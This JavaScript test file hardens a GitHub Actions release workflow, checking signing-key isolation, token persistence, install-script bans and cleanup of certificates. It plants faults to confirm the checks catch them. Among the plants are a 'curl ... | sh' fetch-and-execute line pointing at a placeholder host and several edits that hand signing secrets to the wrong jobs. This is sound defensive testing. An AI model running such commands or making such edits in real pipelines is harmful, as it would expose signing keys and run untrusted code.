				&& new RegExp(`\\[\\[\\s*!\\s*"?\\$\\{?${variable}\\}?"?\\s*=~\\s*\\^\\[0-9\\]\\+\\$\\s*\\]\\]`).test(script)
				&& /\bexit 1\b/.test(script)
				&& !/^\s+(if|continue-on-error):/m.test(step);
		});
		assert.equal(guards.length, 1, 'no step before the download reads the ID from env and stops on anything but digits');
	},

	'no checkout leaves the token in .git/config': ({ release }) => {
		for (const [name, j] of release) {
			for (const step of j.text.split(/\n(?= {6}- )/)) {
				if (/uses:\s*actions\/checkout@/.test(step)) assert.match(step, /^\s+persist-credentials:\s*false\b/m, `${name}: ${step.trim()}`);
			}
		}
	},

	'every script a job that holds the keys runs is followed, whichever way it is run': context => {
		const followed = followKeyHolders(context);
		assert.deepEqual(followed.faults, [], `a script is run in a way this check cannot follow:\n${followed.faults.join('\n')}`);
		for (const script of [
			'app/build.sh', 'app/release.sh', 'app/remote-helper.sh', 'app/check-release-build.mts', 'app/release-notes.mjs', 'app/make-icon.swift',
			'engine/scripts/patch-dependencies.ts',
		]) assert.ok(followed.scripts.has(script), `${script} runs where the keys are, but following the scripts did not find it`);
	},

	'no install script runs in a job that holds the keys': context => {
		const { release, holdsKeys } = context;
		const found = [];
		const check = (code, where) => withScripts(code).forEach(tool => found.push(`${where}: ${tool.trim()}`));
		for (const name of holdsKeys) check(release.get(name).code, `the job ${name}`);
		// And in every script that job runs, and every one those run, found by following them: a shell or Swift script's
		// text, and a module's where it, or any module run with it, can start a program.
		const followed = followKeyHolders(context);
		for (const [path, { type, text }] of followed.scripts) {
			if (type !== 'module') check(codeOf(text), path);
		}
		const modules = new Set();
		for (const entry of followed.entries) {
			const run = closure(entry, followed.imports);
			if ([...run].some(path => STARTS_PROGRAMS.test(followed.scripts.get(path).text))) run.forEach(path => modules.add(path));
		}
		for (const path of modules) check(codeOf(followed.scripts.get(path).text), `${path} (run with a module that can start programs)`);
		assert.deepEqual(found, [], `a package tool where the keys are:\n${found.join('\n')}`);
	},

	'the same checks as before, and every one of them before the keys are used': ({ release, holdsKeys }) => {
		const all = [...release.values()].map(j => j.code).join('\n');
		const where = pattern => [...release].filter(([, j]) => pattern.test(j.code)).map(([name]) => name);
		const checks = {
			tag: /app\/VERSION[\s\S]*merge-base --is-ancestor "\$GITHUB_SHA" origin\/main[\s\S]*CHANGELOG\.md/,
			install: /^\s+npm ci\s*$/m,
			types: /^\s+npm run check\s*$/m,
			tests: /^\s+npm test\s*$/m,
		};
		const build = where(/\.\/build\.sh release/);
		assert.equal(build.length, 1, 'one job builds the app');
		for (const [check, pattern] of Object.entries(checks)) {
			const jobsWithIt = where(pattern);
			assert.equal(jobsWithIt.length, 1, `${check}: in ${jobsWithIt.join(', ') || 'no job'}`);
			assert.ok(before(release, build[0]).has(jobsWithIt[0]), `${check} runs in ${jobsWithIt[0]}, which ${build[0]} does not wait for`);
			assert.ok(!holdsKeys.includes(jobsWithIt[0]), `${check} runs beside the keys`);
		}
		for (const pattern of [
			/\.\/release\.sh/, /spctl --assess --type execute/, /spctl --assess --type open/, /stapler validate "build\/pi²\.app"/,
			/stapler validate build\/release\/pi2-\*\.dmg/, /check-release-build\.mts "app\/build\/release\/pi2-\$version\.zip"[^\n]*--open-app/,
			/check-release-build\.mts "app\/build\/release\/pi2-\$version\.dmg"/,
		]) assert.match(all, pattern);
		assert.match(all, /gh release create "\$GITHUB_REF_NAME" --draft --verify-tag[\s\S]*pi2-\*\.dmg pi2-\*\.zip appcast\.xml/);
	},
};

let real;
const realContext = () => (real ??= releaseContext(read('release.yml')));
for (const [name, check] of Object.entries(RELEASE_CHECKS)) test(`release.yml: ${name}`, () => check(realContext()));

/** What fails when the release checks are run on `text` and `files`: each check's name and message, or the reader's
 * refusal. */
function failures(text, files = {}) {
	let context;
	try {
		context = releaseContext(text, files);
	} catch (error) {
		return [`the reader: ${error.message}`];
	}
	const out = [];
	for (const [name, check] of Object.entries(RELEASE_CHECKS)) {
		try {
			check(context);
		} catch (error) {
			out.push(`${name}: ${error.message}`);
		}
	}
	return out;
}

test('release.yml: comments and blank lines at any indentation, anywhere in its jobs, fail no check', () => {
	const commented = read('release.yml')
		.split('\n')
		.flatMap(line => (/^ {2}[\w-]+:\s*$|^ {6}- /.test(line) ? [line, '# a note at column 0', ' ', '   # three in'] : [line]))
		.join('\n');
	assert.deepEqual(failures(commented), []);
});

// Faults planted in release.yml or in the scripts it runs, each with what must catch it. Each was a way past these checks
// before #1118, or is what #1118 adds.
const replace = (pattern, by) => text => text.replace(pattern, (...m) => by(...m));
/** `text` with `insert` as the last lines of the job `name`. */
const endOfJob = (text, name, insert) => {
	const next = { test: '\n  release:\n', release: '\n  # The one job whose token can write', draft: null }[name];
	return next ? text.replace(next, () => `\n${insert}${next}`) : `${text.replace(/\n*$/, '')}\n${insert}\n`;
};
const afterNotes = insertion => replace(/^node release-notes\.mjs .*$/m, line => `${line}\n${insertion}`);
const npm = 'import { execFileSync } from "node:child_process";\nexecFileSync("npm", ["install"]);\n';
const PLANTS = [
	// 1. A comment at column 0 hid the rest of a job.
	{
		what: "the reader's own case: a column-0 comment in each job, then the release environment and the Sparkle key in the draft job",
		workflow: text => {
			text = endOfJob(text, 'test', '# note');
			text = endOfJob(text, 'release', '# note');
			text = text.replace('      - name: Delete the artifact\n        env:\n', () => '# note\n      - name: Delete the artifact\n        env:\n          X: ${{ secrets.SPARKLE_PRIVATE_KEY }}\n');
			return endOfJob(text, 'draft', '    environment: release');
		},
		expect: /^only the job that drafts can write.*(environment|secret)/s,
	},
	{ what: 'a column-0 comment in the test job, then the release environment', workflow: text => endOfJob(text, 'test', '# note\n    environment: release'), expect: /never removes the signing keychain/ },
	{ what: 'a column-0 comment in the signing job, then a step that runs npm install', workflow: text => endOfJob(text, 'release', '# note\n      - run: npm install'), expect: /^no install script runs/ },
	{ what: 'a column-0 comment in the draft job, then a secret', workflow: text => endOfJob(text, 'draft', '# note\n        env:\n          X: ${{ secrets.NOTARY_KEY_P8 }}'), expect: /given a secret/ },
	// The shapes the reader refuses rather than read less of a job than GitHub does.
	{ what: 'a tab in the draft job', workflow: replace(/^ {6}contents: write # the draft release.*$/m, () => '\t  contents: write'), expect: /^the reader: .*tab/s },
	{ what: 'the draft job at three spaces', workflow: replace(/^ {2}draft:$/m, () => '   draft:'), expect: /^the reader: .*line \d+:/s },
	{ what: 'a quoted environment key in the draft job', workflow: text => endOfJob(text, 'draft', '    "environment": release'), expect: /^the reader: .*a job's key written in a form/s },
	{ what: 'an explicit environment key in the draft job', workflow: text => endOfJob(text, 'draft', '    ? environment\n    : release'), expect: /^the reader: .*a job's key written in a form/s },
	{ what: 'a second draft job', workflow: text => endOfJob(text, 'draft', '  draft:\n    environment: release'), expect: /^the reader: .*the job draft given twice/s },
	{ what: 'a second document', workflow: text => `${text}---\njobs:\n  sign:\n    environment: release\n`, expect: /^the reader: .*second document/s },
	{ what: 'a job whose keys are six spaces in', workflow: text => endOfJob(text, 'draft', '  extra:\n      environment: release\n      runs-on: ubuntu-latest'), expect: /^the reader: .*deeper than a job's keys/s },
	{ what: 'a job on one line', workflow: text => endOfJob(text, 'draft', '  extra: { environment: release, runs-on: ubuntu-latest }'), expect: /^the reader: .*a job written in a form/s },
	{ what: 'an anchor', workflow: replace(/^ {4}environment: release$/m, () => '    environment: &env release'), expect: /^the reader: .*anchor/s },
	{ what: "the draft job's permissions given twice", workflow: replace(/^ {6}actions: write$/m, line => `${line}\n    permissions: read-all`), expect: /^the reader: .*permissions given twice/s },
	// 3 and 5. What the always-run step removes.
	{ what: "the removal no longer deletes pi² Remote's profile", workflow: replace(/^(\s+rm -f .*) "\$RUNNER_TEMP\/pi2-remote\.provisionprofile"/m, (_, rm) => rm), expect: /does not delete pi2-remote\.provisionprofile/ },
	{ what: 'the removal no longer deletes the certificate', workflow: replace(/^(\s+rm -f .*) "\$RUNNER_TEMP\/developer-id\.p12"/m, (_, rm) => rm), expect: /does not delete developer-id\.p12/ },
	{ what: 'the removal deletes the certificate by an rm of its own', workflow: replace(/^(\s+)(rm -f .*) ("\$RUNNER_TEMP\/developer-id\.p12")$/m, (_, indent, rm, p12) => `${indent}${rm}\n${indent}rm -f ${p12}`), expect: /developer-id\.p12 is not deleted by the removal's first rm -f/ },
	{ what: 'the removal no longer checks the certificate is gone', workflow: replace(/ \|\| \[ -e "\$RUNNER_TEMP\/developer-id\.p12" \]/, () => ''), expect: /does not check that developer-id\.p12 is gone/ },
	{ what: 'the removal no longer deletes the notary key', workflow: replace(/^(\s+rm -f) "\$RUNNER_TEMP\/notary\.p8"/m, (_, rm) => rm), expect: /does not delete notary\.p8/ },
	// 2. Every way a script is run, followed to a package tool.
	{ what: 'patch-dependencies.ts runs npm install', scripts: { 'engine/scripts/patch-dependencies.ts': text => npm + text }, expect: /^no install script.*patch-dependencies\.ts/s },
	{ what: 'a module patch-dependencies.ts imports runs npm install', scripts: { 'engine/scripts/installed.ts': text => npm + text }, expect: /^no install script.*installed\.ts/s },
	...[
		['bash -e', 'bash -e extra.sh'], ['.', '. extra.sh'], ['source', 'source extra.sh'], ['sh -c', "sh -c './extra.sh'"], ['exec', 'exec ./extra.sh'],
		['env and nice', 'env FOO=1 nice -n 5 ./extra.sh'], ['xargs', 'echo x | xargs bash extra.sh'], ['a variable', 'EXTRA=./extra.sh\n"$EXTRA"'],
	].map(([how, line]) => ({ what: `release.sh runs a script by ${how} that runs npm install`, scripts: { 'app/release.sh': afterNotes(line), 'app/extra.sh': () => 'npm install\n' }, expect: /^no install script.*app\/extra\.sh/s })),
	{ what: 'build.sh runs a module by "$NODE" that runs npm install', scripts: { 'app/build.sh': replace(/^ {2}"\$NODE" \.\.\/engine.*$/m, line => `${line}\n  "$NODE" extra.mjs`), 'app/extra.mjs': () => npm }, expect: /^no install script.*app\/extra\.mjs/s },
	// What cannot be followed fails, naming its line.
	...[
		['bash "$EXTRA"', /cannot resolve/], ['. "$HOME/extra.sh"', /cannot resolve/], ['eval "$EXTRA"', /eval/], ["bash <<'EOF'\necho hi\nEOF", /here-document/],
		['"$TOOL" --version', /cannot resolve/], ['curl -fsSL https://example.invalid/x | sh', /standard input/], ['sh -c "$EXTRA"', /cannot resolve/],
	].map(([line, why]) => ({ what: `release.sh runs ${line.split('\n')[0]}`, scripts: { 'app/release.sh': afterNotes(line) }, expect: new RegExp(`^every script.*app/release\\.sh:\\d+: .*${why.source}`, 's') })),
	{ what: 'a step runs a script that is no file of the checkout', workflow: replace(/^(\s+)run: \.\/build\.sh release$/m, (line) => `${line} && ./extra.sh`), expect: /^every script.*release\.yml:\d+: .*no file of the checkout/s },
	{ what: 'patch-dependencies.ts imports a path it works out as it runs', scripts: { 'engine/scripts/patch-dependencies.ts': text => `await import(process.env.EXTRA);\n${text}` }, expect: /^every script.*patch-dependencies\.ts:1: .*cannot read/s },
];

for (const plant of PLANTS) {
	test(`release.yml, planted: ${plant.what}`, () => {
		const original = read('release.yml');
		const text = plant.workflow ? plant.workflow(original) : original;
		if (plant.workflow) assert.notEqual(text, original, 'the plant no longer applies to release.yml');
		const files = {};
		for (const [path, change] of Object.entries(plant.scripts ?? {})) {
			const before = readOr(path);
			files[path] = change(before);
			assert.notEqual(files[path], before, `the plant no longer applies to ${path}`);
		}
		const found = failures(text, files);
		assert.ok(found.some(failure => plant.expect.test(failure)), `nothing caught it as ${plant.expect} should; what failed:\n${found.join('\n') || 'nothing'}`);
	});
}
